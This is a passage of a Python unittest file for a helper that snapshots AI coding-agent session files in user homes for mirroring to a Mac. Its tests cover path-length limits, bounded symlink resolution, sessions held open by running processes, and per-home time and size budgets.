        # 86 of U+0390 is 172 bytes here, and 258 characters once the Mac
        # spells it decomposed, past APFS's 255 a name. A path past what
        # the Mac's mirror can hold is the same.
        long_name = "ΐ" * 86
        planted = self.put(os.path.join(self.a, ".claude", "projects", long_name, "s.jsonl"),
                           b'{"x":1}\n')
        deep = self.put(os.path.join(self.a, ".codex", "sessions", ("d" * 200 + "/") * 4
                                     + "rollout-x.jsonl"), b'{"x":1}\n')
        fine = self.put(os.path.join(self.a, ".claude", "projects", "p", "s.jsonl"), b'{"x":1}\n')
        other = self.put(os.path.join(self.b, ".grok", "active_sessions.json"), b"{}")
        snap = helper.snapshot()
        listed = [item["path"] for item in snap["files"]] + [item["path"] for item in snap["dirs"]]
        self.assertFalse([path for path in listed if long_name in path])
        omissions = dict((item["path"], item["reason"]) for item in snap["omitted"])
        self.assertIn("Mac", omissions.get(planted, ""))
        self.assertIn(fine, listed)
        self.assertIn(other, listed)
        self.assertIn("Mac", omissions.get(deep, ""))
        self.assertFalse([path for path in listed if "d" * 200 in path])
        self.assertNotIn(self.a, omissions)

    def test_mirror_bounds_count_the_macs_spelling(self):
        self.assertTrue(helper.mirrorable("/home/u/" + "a" * 255))
        self.assertFalse(helper.mirrorable("/home/u/" + "a" * 256))
        self.assertTrue(helper.mirrorable("/home/u/" + "ΐ" * 85))
        self.assertFalse(helper.mirrorable("/home/u/" + "ΐ" * 86))
        # A byte that is not UTF-8 is sent as U+FFFD, one character.
        self.assertTrue(helper.mirrorable("/home/u/" + "\udcff" * 200))
        # U+2126 decomposes to two bytes, but the Mac keeps its three.
        self.assertFalse(helper.mirrorable("/" + "Ω" * 200 + "/" + "Ω" * 100))
        self.assertTrue(helper.mirrorable("/" + "x/" * 383))
        self.assertFalse(helper.mirrorable("/" + "x/" * 385))

    def test_snapshot_names_users_whose_processes_were_cut(self):
        os.makedirs(self.a)
        seen = {}

        def cut(warnings, over, owners):
            seen["owners"] = owners
            over.append("u")
            return []
        with mock.patch.object(helper, "agent_processes", side_effect=cut):
            snap = helper.snapshot()
        self.assertEqual(snap["processes_over"], ["u"])
        # The owners of the snapshot's homes are fitted first.
        self.assertEqual(seen["owners"], set([os.stat(self.a).st_uid]))

    def test_every_category_the_mac_counts_fits_its_limit(self):
        # RemoteSnapshot.decode counts homes, files, chunks, dirs,
        # omissions, warnings, processes and open files against 200,000.
        # Homes are root's to make; allow a generous thousand, each with all
        # the directories its summary may name, which count one by one.
        worst = (helper.SNAPSHOT_RECORDS_BUDGET + 1000 * (1 + helper.MAX_LEFT_OUT_NAMED)
                 + helper.MAX_WARNINGS + helper.MAX_AGENT_PROCESSES + helper.MAX_OPEN_TOTAL)
        self.assertLessEqual(worst, 200000)

    def test_sparse_files_just_under_the_whole_limit_stay_within_the_budget(self):
        for i in range(12):
            path = os.path.join(self.a, ".claude", "sessions", "s%02d.json" % i)
            os.makedirs(os.path.dirname(path), exist_ok=True)
            with open(path, "wb") as handle:
                handle.truncate(helper.WHOLE_MAX_BYTES - 1)
        os.makedirs(os.path.join(self.a, ".claude", "projects"))
        other = self.put(os.path.join(self.b, ".grok", "active_sessions.json"), b"{}")
        line = helper.json_line(helper.snapshot())
        self.assertLess(len(line), helper.SNAPSHOT_BYTES_BUDGET * 4 // 3 + 1024 * 1024)
        snap = json.loads(line)
        self.assertIn(other, [item["path"] for item in snap["files"]])


class RealPathTests(unittest.TestCase):
    """real_path resolves a path anyone may have built, in a home root
    looks into, so what it costs is bounded whatever the links say, and
    the same on every python."""

    def setUp(self):
        self.base = os.path.realpath(tempfile.mkdtemp(prefix="swarmbar-real-"))
        self.addCleanup(shutil.rmtree, self.base, True)

    def chain(self, length, text="%s"):
        """The first of `length` links, each to the next, the last to a
        directory."""
        links = tempfile.mkdtemp(prefix="chain-", dir=self.base)
        os.mkdir(os.path.join(links, "l%d" % length))
        for n in range(length):
            os.symlink(text % ("l%d" % (n + 1)), os.path.join(links, "l%d" % n))
        return os.path.join(links, "l0"), os.path.join(links, "l%d" % length)

    def test_a_chain_past_the_kernels_limit_fails_at_the_limit(self):
        head, end = self.chain(helper.LINK_HOPS_MAX)
        self.assertEqual(helper.real_path(os.path.join(head, "x")), os.path.join(end, "x"))
        for length in (helper.LINK_HOPS_MAX + 1, 1500):
            head, _ = self.chain(length)
            with Touched() as touched, self.assertRaises(OSError) as raised:
                helper.real_path(os.path.join(head, "x"))
            self.assertEqual(raised.exception.errno, errno.ELOOP)
            self.assertLessEqual(touched.calls["readlink"], helper.LINK_HOPS_MAX + 1)
            self.assertLessEqual(touched.calls["lstat"], 2 * helper.LINK_HOPS_MAX)

    def test_a_link_that_leads_to_itself_fails(self):
        loop = os.path.join(self.base, "loop")
        os.symlink("loop", loop)
        with self.assertRaises(OSError) as raised:
            helper.real_path(loop)
        self.assertEqual(raised.exception.errno, errno.ELOOP)

    def test_the_names_links_add_are_bounded_too(self):
        # Forty links, each naming hundreds of components, were forty times
        # hundreds of looks for each name that led into them.
        os.mkdir(os.path.join(self.base, "d"))
        for filler in ("d/../", "./", "/"):
            text = "./" + filler * (900 // len(filler)) + "%s"
            head, _ = self.chain(helper.LINK_HOPS_MAX, text)
            os.mkdir(os.path.join(os.path.dirname(head), "d"))
            with Touched() as touched, self.assertRaises(OSError) as raised:
                helper.real_path(head)
            self.assertEqual(raised.exception.errno, errno.ELOOP)
            self.assertLessEqual(sum(touched.calls.values()),
                                 helper.MAX_RESOLVED_NAMES + 2 * helper.LINK_HOPS_MAX, filler)

    def test_it_answers_as_os_path_realpath_does(self):
        # Over trees of directories, files, links of every spelling (in,
        # out, climbing, to nothing) and names that are not there.
        rng = random.Random(20261223)
        compared = 0
        for tree in range(12):
            root = os.path.join(self.base, "t%d" % tree)
            os.mkdir(root)
            directories, made = [root], []
            for index in range(40):
                parent = rng.choice(directories)
                path = os.path.join(parent, "n%d" % index)
                kind = rng.random()
                if kind < 0.35:
                    os.mkdir(path)
                    directories.append(path)
                elif kind < 0.5:
                    open(path, "w").close()
                else:
                    # Only to what was made before, so nothing loops.
                    aim = rng.choice(made + directories)
                    text = rng.choice((
                        aim, os.path.relpath(aim, os.path.realpath(parent)),
                        os.path.join(aim, "..", os.path.basename(aim)), aim + "/",
                        os.path.join(aim, "missing"), "//" + aim.lstrip("/")))
                    os.symlink(text, path)
                made.append(path)
            for path in made + directories:
                for asked in (path, os.path.join(path, "gone", "x"), os.path.join(path, "..", "y")):
                    # A chain of links through links may pass the limit,
                    # which os.path.realpath does not have.
                    try:
                        found = helper.real_path(asked)
                    except OSError as error:
                        self.assertEqual(error.errno, errno.ELOOP)
                        continue
                    self.assertEqual(found, os.path.realpath(asked), asked)
                    compared += 1
        self.assertGreater(compared, 1000)

    def test_a_relative_path_and_a_null_byte(self):
        self.assertEqual(helper.real_path("x"), os.path.join(os.path.realpath(os.getcwd()), "x"))
        with self.assertRaises(OSError):
            helper.real_path(self.base + "/a\x00b/c")

    def test_an_accounts_home_in_another_users_directory_costs_a_few_looks(self):
        # Whose a directory is takes resolving every account's home, and a
        # bot's may lie in its keeper's, who can put any number of links in
        # the way. That failed every snapshot and probe of the host.
        head, _ = self.chain(1500)
        home, stray, behind = [os.path.join(self.base, name) for name in ("u", "lost+found", "bot")]
        for path in (home, stray):
            os.mkdir(path)
        os.symlink(head, behind)
        uid, gid = os.getuid(), os.getgid()

        def account(name, uid, home):
            return mock.Mock(pw_name=name, pw_uid=uid, pw_gid=gid, pw_dir=home)
        mine = account("u", uid, home)
        real, read = os.readlink, []
        for keeps, refused in ((os.path.join(head, "bot"), False), (behind, True)):
            del read[:]
            with mock.patch.dict(os.environ, {}), \
                    mock.patch.object(helper, "home_candidates", return_value=[stray, home, behind]), \
                    mock.patch("pwd.getpwall", return_value=[account("bot", uid + 1, keeps), mine]), \
                    mock.patch("pwd.getpwuid", return_value=mine), \
                    mock.patch.object(helper, "run_command", FakeRunner(ps="")), \
                    mock.patch.object(helper.os, "readlink",
                                      lambda path, **options: read.append(path) or real(path, **options)), \
                    mock.patch.object(helper.os.path, "realpath", too_deep_under(head, behind)):
                os.environ.pop("SWARMBAR_HELPER_HOMES")
                snap = helper.snapshot()
                probed = helper.probe()
            # Once for the account and once for the link beside the homes,
            # each time either is asked about.
            self.assertLess(len(read), 24 * helper.LINK_HOPS_MAX)
            for found in (snap, probed):
                self.assertTrue(found["ok"])
                self.assertEqual([each["path"] for each in found["homes"]], [home])
                # It is somebody's home and cannot be looked at, which is
                # said. A directory that is nobody's says nothing.
                self.assertEqual([w for w in found["warnings"] if behind in w] != [], refused)
                self.assertFalse([w for w in found["warnings"] if stray in w])
        self.addCleanup(forget_snapshots)


class HeldRolloutTests(unittest.TestCase):
    """Codex writes nothing more to a rollout while its prompt waits, so a
    thread that has been asking since yesterday is one whose file is a day
    old. What says it may still be asking is the process holding it open."""

    def setUp(self):
        stop_the_clock(self)
        self.base = os.path.realpath(tempfile.mkdtemp(prefix="swarmbar-held-"))
        self.addCleanup(shutil.rmtree, self.base, True)
        os.mkdir(os.path.join(self.base, "data"))
        os.symlink("data", os.path.join(self.base, "homes"))
        self.home = os.path.join(self.base, "homes", "u")
        self.real = os.path.join(self.base, "data", "u")
        env = mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": self.home})
        env.start()
        self.addCleanup(env.stop)
        forget_snapshots()
        self.addCleanup(forget_snapshots)
        os.mkdir(self.real)
        self.user = helper.home_owner(self.home)[0]

    def rollout(self, day, age, sessions=".codex/sessions"):
        """(the path the snapshot lists, the one the kernel names)"""
        relative = "2026/12/%02d/rollout-%02d.jsonl" % (day, day)
        real = os.path.join(self.real, sessions, relative)
        os.makedirs(os.path.dirname(real), exist_ok=True)
        with open(real, "w") as handle:
            handle.write('{"type":"session_meta"}\n{"type":"response_item"}\n')
        os.utime(real, (time.time() - age, time.time() - age))
        return os.path.join(self.home, ".codex", "sessions", relative), real

    OLD = helper.DISCOVERY_WINDOW_SECONDS + 3600

    def snapshot(self, *processes):
        """A snapshot of a host running these (user, comm, open files)."""
        table = [{"pid": 100 + index, "ppid": 1, "user": user, "tty": "", "comm": comm,
                  "args": comm, "cwd": "/", "pane": None, "open": list(paths)}
                 for index, (user, comm, paths) in enumerate(processes)]
        with mock.patch.object(helper, "agent_processes", return_value=table):
            return helper.snapshot()

    def files(self, snap):
        return [item["path"] for item in snap["files"]]

    def test_an_old_rollout_its_owners_codex_holds_open_is_listed(self):
        fresh, fresh_real = self.rollout(23, 60)
        asking, asking_real = self.rollout(21, self.OLD)
        closed, _ = self.rollout(20, self.OLD)
        for foreign in (None, os.geteuid()):
            forget_snapshots()
            with mock.patch.object(helper, "cross_user", return_value=foreign):
                snap = self.snapshot((self.user, "codex", [fresh_real, asking_real]))
                self.assertEqual(sorted(self.files(snap)), [asking, fresh])
                item = [item for item in snap["files"] if item["path"] == asking][0]
                self.assertTrue(decode_chunks(item)[0][1].startswith(b'{"type":"session_meta"}'))
                self.assertEqual(item["mtime"], os.stat(asking).st_mtime)
                self.assertEqual(snap["omitted"], [])
                # Listed for as long as it is open, at no further cost.
                again = self.snapshot((self.user, "codex", [asking_real]))
                item = [item for item in again["files"] if item["path"] == asking][0]
                self.assertEqual(item["chunks"], [])
                self.assertEqual(self.files(self.snapshot((self.user, "codex", []))), [fresh])
        self.assertNotIn(closed, self.files(snap))

    def test_only_the_homes_own_codex_counts(self):
        # Any account may hold a readable file open, or name a process codex.
        _, real = self.rollout(21, self.OLD)
        for holder in (("someone-else", "codex", [real]), (self.user, "agy", [real]),
                       (self.user, "codex", [real + ".jsonl", "/x/" + os.path.basename(real)])):
            self.assertEqual(self.files(self.snapshot(holder)), [], holder)

    def test_a_codex_directory_linked_within_the_home_is_matched_where_it_is(self):
        old, real = self.rollout(21, self.OLD, sessions="dotfiles/codex/sessions")
        os.symlink("dotfiles/codex", os.path.join(self.real, ".codex"))
        for foreign in (None, os.geteuid()):
            forget_snapshots()
            with mock.patch.object(helper, "cross_user", return_value=foreign):
                self.assertEqual(self.files(self.snapshot((self.user, "codex", [real]))), [old])

    def test_a_held_rollout_keeps_to_the_budgets_and_is_never_dropped_unsaid(self):
        old, real = self.rollout(21, self.OLD)
        for name, limit in (("HOME_BYTES_BUDGET", 1), ("MAX_FILES_PER_HOME", 0)):
            forget_snapshots()
            with mock.patch.object(helper, name, limit):
                snap = self.snapshot((self.user, "codex", [real]))
            self.assertEqual(self.files(snap), [])
            self.assertEqual([item["path"] for item in snap["omitted"]], [old])

    def test_the_newest_rollouts_come_first_when_not_all_fit(self):
        # Sessions left open for days must not push the ones being worked
        # in back to a later snapshot, whichever budget runs out.
        fresh, _ = self.rollout(23, 60)
        idle = [self.rollout(day, self.OLD) for day in range(1, 6)]
        size = os.path.getsize(fresh)
        # A walk lists each directory for its rollouts and then for its
        # directories, and 24 entries reach into the newest day and no other.
        for name, limit in (("HOME_BYTES_BUDGET", 3 * size), ("MAX_WALK_ENTRIES", 24)):
            forget_snapshots()
            with mock.patch.object(helper, name, limit):
                snap = self.snapshot((self.user, "codex", [real for _, real in idle]))
            self.assertEqual(self.files(snap)[0], fresh, name)
            self.assertNotIn(idle[0][0], self.files(snap), name)
            self.assertTrue(snap["omitted"], name)

    def test_without_a_process_table_rollouts_are_listed_by_age(self):
        fresh, _ = self.rollout(23, 60)
        self.rollout(21, self.OLD)
        with mock.patch.object(helper, "agent_processes", return_value=None):
            snap = helper.snapshot()
        self.assertEqual(self.files(snap), [fresh])
        # The Mac offers no keys while this is so.
        self.assertTrue(snap["processes_failed"])

    def test_the_processes_are_read_before_the_files(self):
        # Read the other way round, a rollout could go unlisted by a
        # listing made before the table that says it is open.
        made = []

        def table(warnings, over=None, owners=None):
            made.append(self.rollout(21, self.OLD))
            return [{"pid": 100, "ppid": 1, "user": self.user, "tty": "", "comm": "codex",
                     "args": "codex", "cwd": "/", "pane": None, "open": [made[0][1]]}]
        with mock.patch.object(helper, "agent_processes", side_effect=table):
            self.assertEqual(self.files(helper.snapshot()), [made[0][0]])

    def test_a_user_whose_records_are_left_out_still_has_open_rollouts_listed(self):
        old, real = self.rollout(21, self.OLD)
        with mock.patch.object(helper, "MAX_PROCESS_BYTES_PER_USER", 10):
            snap = self.snapshot((self.user, "codex", [real]))
        self.assertEqual((snap["processes"], snap["processes_over"]), ([], [self.user]))
        self.assertEqual(self.files(snap), [old])


class OpenGrokTests(unittest.TestCase):
    """One Grok process holds every session opened in it, and its terminal can
    show the prompt of any. One that asked before the window has written
    nothing since. Grok's own list says that it is still open."""

    OLD = helper.DISCOVERY_WINDOW_SECONDS + 3600

    def setUp(self):
        stop_the_clock(self)
        self.home = os.path.realpath(tempfile.mkdtemp(prefix="swarmbar-open-grok-"))
        self.addCleanup(shutil.rmtree, self.home, True)
        for patch in (mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": self.home}),
                      mock.patch.object(helper, "agent_processes", return_value=[])):
            patch.start()
            self.addCleanup(patch.stop)
        forget_snapshots()
        self.addCleanup(forget_snapshots)

    def put(self, relative, data):
        path = os.path.join(self.home, ".grok", relative)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "wb") as handle:
            handle.write(data)
        return path

    def session(self, name, subagents=(), project="p"):
        """An old session: the paths of its events, and of what Grok notes of
        its subagents."""
        base = "sessions/%s/%s/" % (project, name)
        files = [self.put(base + "summary.json", b"{}"), self.put(base + "events.jsonl", b'{"type":"x"}\n'),
                 self.put(base + "updates.jsonl", b'{"params":{}}\n')]
        notes = [self.put(base + "subagents/%s/meta.json" % child, b'{"status":"completed"}')
                 for child in subagents]
        for path in files + notes:
            os.utime(path, (time.time() - self.OLD, time.time() - self.OLD))
        return files[1], notes

    def snapshot(self):
        forget_snapshots()
        return helper.snapshot()

    def listed(self, snap):
        """What the snapshot has of the sessions."""
        return sorted(item["path"] for item in snap["files"] if "/sessions/" in item["path"])

    def test_an_old_session_grok_has_open_is_listed(self):
        first, first_notes = self.session("first", ["one", "two"])
        second, second_notes = self.session("second", ["three"], project="q")
        closed, closed_notes = self.session("closed", ["four"])
        # As Grok 1.0 writes them, and as a bare id.
        self.put("active_sessions.json", json.dumps(
            [{"session_id": "first", "pid": 7, "cwd": "/work/p"}, "second"]).encode("utf-8"))
        for foreign in (None, os.geteuid()):
            with mock.patch.object(helper, "cross_user", return_value=foreign):
                snap = self.snapshot()
                self.assertEqual(self.listed(snap), sorted([first, second] + first_notes + second_notes))
                self.assertEqual(snap["omitted"], [])
                item = [item for item in snap["files"] if item["path"] == first][0]
                self.assertEqual(decode_chunks(item), [(0, b'{"type":"x"}\n')])
                # As before, every subagent is named, whoever started it.
                names = [os.path.basename(item["path"]) for item in snap["dirs"]]
                self.assertLess(set(["one", "two", "three", "four"]), set(names))
                # For as long as it is open, at no further cost.
                again = helper.snapshot()
                self.assertEqual(self.listed(again), self.listed(snap))
                self.assertFalse([item for item in again["files"] if item["chunks"]])

        self.put("active_sessions.json", b'["second"]')
        self.assertEqual(self.listed(self.snapshot()), sorted([second] + second_notes))

    def test_a_session_nobody_has_used_is_listed_as_read(self):
        # Grok makes the file with the session and writes nothing in it until
        # the first prompt. Left out, it could not be told from one that asks.
        unused, _ = self.session("unused")
        self.put("active_sessions.json", b'["unused"]')

        def write(data):
            with open(unused, "wb") as handle:
                handle.write(data)
            os.utime(unused, (time.time() - self.OLD, time.time() - self.OLD))
        write(b"")
        for foreign in (None, os.geteuid()):
            with mock.patch.object(helper, "cross_user", return_value=foreign):
                snap = self.snapshot()
                (item,) = [item for item in snap["files"] if item["path"] == unused]
                self.assertEqual((item["size"], item["reset"], decode_chunks(item)), (0, True, [(0, b"")]))
                self.assertEqual(snap["omitted"], [])
                (again,) = [item for item in helper.snapshot()["files"] if item["path"] == unused]
                self.assertEqual((again["size"], again["reset"], again["chunks"]), (0, False, []))
        # What is written then is all there is, from the first byte.
        write(b'{"type":"y"}\n')
        (item,) = [item for item in helper.snapshot()["files"] if item["path"] == unused]
        self.assertEqual((item["reset"], decode_chunks(item)), (False, [(0, b'{"type":"y"}\n')]))

        # Begun and not finished is not nothing, and one that cannot be read
        # was not looked at, however little is in it.
        write(b'{"type":"x"')
        self.assertEqual(self.snapshot()["omitted"], [{"path": unused, "reason": "no complete record yet"}])
        write(b"")
        with mock.patch.object(helper, "tail_window", return_value=None):
            self.assertEqual(self.snapshot()["omitted"], [{"path": unused, "reason": "unreadable"}])

    def test_no_other_file_is_listed_empty(self):
        # One that is written anew can be caught with nothing in it, and an
        # empty copy on the Mac would end every session it told of.
        path = os.path.join(self.home, ".kimi-code", "session_index.jsonl")
        os.makedirs(os.path.dirname(path))
        updates = self.put("sessions/p/fresh/updates.jsonl", b"")
        for data in (b'{"sessionId":"s"}\n', b""):
            with open(path, "wb") as handle:
                handle.write(data)
            snap = helper.snapshot()
            self.assertEqual([item["path"] for item in snap["files"]], [path] if data else [])
            left = {item["path"]: item["reason"] for item in snap["omitted"]}
            self.assertEqual(left, dict.fromkeys([updates] + ([] if data else [path]), "no complete record yet"))

    def test_a_list_that_names_nothing_leaves_it_to_age(self):
        self.session("open", ["one"])
        fresh = self.put("sessions/p/fresh/events.jsonl", b'{"type":"x"}\n')
        long = json.dumps(["open", "x" * helper.OPEN_GROK_MAX_BYTES]).encode("utf-8")
        for data in (None, b"", b"{", b"[" * 100000, b'["\xff", "open"]', b'{"id":"open"}', b'"open"',
                     b'[1, null, true, {"id": 5}, {"id": ["open"]}, ["open"]]',
                     b'["open", ' + b"9" * 5000 + b"]", long):
            if data is not None:
                self.put("active_sessions.json", data)
            snap = self.snapshot()
            self.assertEqual(self.listed(snap), [fresh], data and data[:40])
            self.assertTrue(snap["ok"])


class SnapshotTimeTests(unittest.TestCase):
    """Whatever one home's owner makes slow to look at, the snapshot ends
    well inside the Mac's 30 seconds, and only that home is cut short."""

    MAC_SECONDS = 30

    def setUp(self):
        self.base = os.path.realpath(tempfile.mkdtemp(prefix="swarmbar-time-"))
        self.addCleanup(shutil.rmtree, self.base, True)
        self.now = [1000.0]
        for patch in (mock.patch.object(helper.time, "monotonic", lambda: self.now[0]),
                      mock.patch.object(helper, "agent_processes", return_value=[])):
            patch.start()
            self.addCleanup(patch.stop)
        forget_snapshots()
        self.addCleanup(forget_snapshots)

    def homes(self, *names):
        """These homes, each holding a session of three tools, watched
        together from here on."""
        paths = [os.path.join(self.base, name) for name in names]
        for home in paths:
            for relative in (".claude/projects/p/s.jsonl", ".grok/active_sessions.json",
                             ".codex/sessions/2026/12/23/rollout-x.jsonl"):
                self.put(os.path.join(home, relative))
        env = mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": ":".join(paths)})
        env.start()
        self.addCleanup(env.stop)
        return paths

    def put(self, path, data=b'{"x":1}\n'):
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "wb") as handle:
            handle.write(data)
        return path

    def slowed(self, name, homes, seconds, owner=helper):
        """`owner`'s function `name`, taking `seconds` of the clock for a
        call about any of `homes` or anything in one."""
        real = getattr(owner, name)

        def slow(*args, **kwargs):
            if any((str(arg) + "/").startswith(home + "/") for arg in args for home in homes):
                self.now[0] += seconds
            return real(*args, **kwargs)
        return mock.patch.object(owner, name, slow)

    def snapshot(self, since=True):
        """(snapshot, seconds of the clock it took)"""
        began = self.now[0]
        snap = helper.snapshot(since)
        return snap, self.now[0] - began

    def listed(self, snap, home):
        return [item["path"][len(home):] for key in ("files", "dirs", "omitted")
                for item in snap[key] if item["path"] == home or item["path"].startswith(home + "/")]

    def reason(self, snap, home):
        return dict((item["path"], item["reason"]) for item in snap["omitted"]).get(home)

    def test_a_slow_home_is_cut_short_and_every_other_home_is_whole(self):
        slow, other = self.homes("a", "b")
        for index in range(60):
            self.put(os.path.join(slow, ".grok", "sessions", "w", "s%02d" % index, "events.jsonl"))
        whole = self.listed(self.snapshot()[0], other)
        self.assertEqual(len([path for path in whole if path.endswith((".jsonl", ".json"))]), 3)
        helper.SHIPPED.clear()
        self.assertLess(helper.FILE_BUDGET_SECONDS, self.MAC_SECONDS / 2)
        # First in turn, and then last, with all that the other leaves.
        for most in (helper.FILE_BUDGET_SECONDS / 2, helper.FILE_BUDGET_SECONDS):
            with self.slowed("file_chunks", [slow], 0.5):
                snap, took = self.snapshot()
            self.assertLessEqual(took, most + 0.5)
            self.assertIn("time", self.reason(snap, slow))
            self.assertEqual(self.listed(snap, other), whole)
            # What was reached is listed.
            self.assertTrue([item for item in snap["files"] if item["path"].startswith(slow + "/")])

    def test_a_slow_home_has_the_time_that_others_leave(self):
        # Cut at a fixed share, an honest home on a slow disk was cut on
        # every snapshot and always at the same place, with most of the time
        # for all of them unused.
        homes = self.homes(*["h%d" % index for index in range(6)])
        for home in (homes[0], homes[3]):
            for index in range(40):
                self.put(os.path.join(home, ".grok", "sessions", "w", "s%02d" % index, "events.jsonl"))
        for name, seconds in (("file_chunks", 0.1), ("stat_or_note", 0.02)):
            forget_snapshots()
            with self.slowed(name, [homes[0], homes[3]], seconds):
                for turn in range(3):
                    snap, took = self.snapshot()
                    # And the last file's, with the directories above it.
                    self.assertLessEqual(took, helper.FILE_BUDGET_SECONDS + 0.5)
                self.assertGreater(took, 2 * helper.FILE_SECONDS_PER_HOME)
                for home in homes:
                    self.assertIsNone(self.reason(snap, home), (name, home))
        # Nor does one that takes all it can get have what the homes that
        # come after it may need.
        forget_snapshots()
        with self.slowed("file_chunks", homes[:1], 0.5):
            snap, took = self.snapshot()
        self.assertLessEqual(took, helper.FILE_SECONDS_PER_HOME + 0.5)
        self.assertEqual([self.reason(snap, home) is None for home in homes], [False] + [True] * 5)

    def test_profiles_have_the_time_that_others_leave_as_well(self):
        home, other = self.homes("a", "b")
        for index in range(7):
            self.put(os.path.join(home, ".claude-%d" % index, "projects", "p", "s.jsonl"))
        with self.slowed("claude_root", [home], 0.25):
            self.snapshot()
            snap, took = self.snapshot()
        self.assertGreater(took, 2 * helper.ROOT_SECONDS_PER_HOME)
        self.assertIsNone(self.reason(snap, home))
        self.assertEqual(len([path for path in self.listed(snap, home) if path.endswith("/p/s.jsonl")]), 8)

    def test_a_cut_falls_on_the_project_folders_that_changed_longest_ago(self):
        # They were looked through by name, so whichever sessions sorted
        # last were never listed, however new they were.
        home, _ = self.homes("a", "b")
        projects = os.path.join(home, ".claude", "projects")
        folders = [os.path.join(projects, "-w-%02d" % index) for index in range(60)]
        for index, folder in enumerate(folders):
            self.put(os.path.join(folder, "s.jsonl"))
            # Neither the order of the names nor the opposite one.
            changed = time.time() - 60 * ((index * 23) % 60) - 60
            os.utime(folder, (changed, changed))
        # One is a link, and what counts is when its sessions came to be.
        moved = os.path.join(home, "elsewhere")
        os.rename(folders[0], moved)
        os.symlink(moved, folders[0])
        order = sorted(folders, key=lambda folder: -os.stat(folder).st_mtime)
        self.assertEqual(order[0], folders[0])
        for foreign in (None, os.geteuid()):
            forget_snapshots()
            with mock.patch.object(helper, "cross_user", return_value=foreign), \
                    self.slowed("stat_or_note", [projects], 0.2):
                snap, _ = self.snapshot()
            self.assertIn("time", self.reason(snap, home))
            listed = set(os.path.dirname(item["path"]) for item in snap["files"]) & set(folders)
            self.assertGreater(len(listed), 5)
            self.assertLess(len(listed), 50)
            self.assertEqual(listed, set(order[:len(listed)]))
        # One that cannot be looked at is looked at last, and said to be so.
        os.symlink("-w-loop", os.path.join(projects, "-w-loop"))
        snap, _ = self.snapshot()
        self.assertEqual([item["path"] for item in snap["omitted"]], [os.path.join(projects, "-w-loop")])
        self.assertTrue(set(folders) <= set(os.path.dirname(item["path"]) for item in snap["files"]))

    def test_a_home_whose_turn_comes_again_goes_on_from_what_it_sent(self):
        # What a snapshot did not come to was forgotten and shipped whole the
        # next time, so homes that take turns sent the same megabytes over
        # and over, and those counted against what the others may send.
        homes = self.homes(*["h%02d" % index for index in range(20)])
        ships, back, last = collections.Counter(), 0, set()
        with self.slowed("file_chunks", homes, 0.4):
            for turn in range(12):
                snap, _ = self.snapshot()
                listed = set(item["path"] for item in snap["files"])
                for item in snap["files"]:
                    ships[item["path"]] += bool(item["chunks"])
                    returned = item["path"] not in last and ships[item["path"]] and not item["chunks"]
                    back += bool(returned)
                    # The Mac looks at its copy then: it has remembered
                    # nothing of the file meanwhile.
                    self.assertEqual(item.get("since"), item["mtime"] if returned else None)
                last = listed
        self.assertGreater(back, 20)
        self.assertEqual(len(ships), 3 * len(homes))
        self.assertEqual(set(ships.values()), {1})

    def cut_off(self, home):
        """A snapshot that comes to nothing in `home`, and says so."""
        with self.slowed("claude_root", [home], 20):
            snap, _ = self.snapshot()
        self.assertIn("time", self.reason(snap, home))
        self.assertFalse([item for item in snap["files"] if item["path"].startswith(home + "/")])
        return snap

    def entry(self, snap, path):
        return next((item for item in snap["files"] if item["path"] == path), None)

    def test_growth_goes_on_past_the_snapshots_that_left_a_file_out(self):
        home, _ = self.homes("a", "b")
        path = self.put(os.path.join(home, ".grok", "sessions", "w", "s", "events.jsonl"), b'{"n":1}\n' * 50)
        self.snapshot()
        before = os.stat(path)
        self.cut_off(home)
        with open(path, "ab") as handle:
            handle.write(b'{"n":2}\n')
        os.utime(path, (before.st_mtime + 5, before.st_mtime + 5))
        self.cut_off(home)
        item = self.entry(self.snapshot()[0], path)
        self.assertEqual((item["reset"], decode_chunks(item)), (False, [(before.st_size, b'{"n":2}\n')]))
        # As of when the copy that growth goes on from had last changed.
        self.assertEqual(item["since"], before.st_mtime)
        # Listed again since, so what the Mac has is what this helper thinks.
        self.assertNotIn("since", self.entry(self.snapshot()[0], path))
        # One that ships whole says nothing of what came before.
        self.cut_off(home)
        self.put(path, b'{"n":3}\n')
        item = self.entry(self.snapshot()[0], path)
        self.assertTrue(item["reset"])
        self.assertNotIn("since", item)

    def test_a_mac_that_does_not_look_has_what_was_left_out_whole_again(self):
        # An older one takes a record that is no fresh start on trust, and
        # may have let its copy go since.
        home, _ = self.homes("a", "b")
        self.snapshot(since=False)
        with self.slowed("claude_root", [home], 20):
            snap, _ = self.snapshot(since=False)
        self.assertIn("time", self.reason(snap, home))
        self.assertEqual(helper.KEPT, {})
        back = [item for item in self.snapshot(since=False)[0]["files"] if item["path"].startswith(home + "/")]
        self.assertEqual([(item["reset"], "since" in item) for item in back], [(True, False)] * 3)

    def test_a_mirror_reads_like_the_host_wherever_the_snapshots_were_cut(self):
        # The Mac's part of it: what no record names goes, unless it lies in
        # what was left out, and a record that is no fresh start lands on a
        # copy that is as this helper last sent it.
        homes, rng = self.homes("a", "b", "c"), random.Random(20261224)
        files = [os.path.join(home, relative) for home in homes for relative in (
            ".claude/projects/p/s.jsonl", ".claude/projects/q/s.jsonl", ".grok/active_sessions.json",
            ".grok/sessions/w/s/events.jsonl", ".codex/sessions/2026/12/23/rollout-x.jsonl")]
        mirror, back, cuts, now = {}, 0, collections.Counter(), time.time() - 4000

        def left_out(path, snap):
            names = [name for item in snap["omitted"] for name in item.get("only", [item["path"]])]
            return any(path == name or path.startswith(name + "/") for name in names)
        for step in range(150):
            for path in rng.sample(files, 5):
                kind, now = rng.random(), now + 1
                line = b'{"s":%d,"p":"%s"}\n' % (step, b"x" * rng.choice((5, 300, 90000)))
                if kind < 0.1 and os.path.exists(path):
                    os.remove(path)
                    continue
                with open(self.put(path) if not os.path.exists(path) else path,
                          "wb" if kind < 0.25 or path.endswith(".json") else "ab") as handle:
                    handle.write(line)
                os.utime(path, (now, now))
            with self.slowed("file_chunks", rng.sample(homes, 2), rng.choice((0, 0.4, 2, 6))), \
                    self.slowed("claude_root", rng.sample(homes, 1), rng.choice((0, 0, 9))):
                snap, _ = self.snapshot()
            cuts.update("only" if "only" in item else "whole" for item in snap["omitted"])
            listed = dict((item["path"], item) for item in snap["files"])
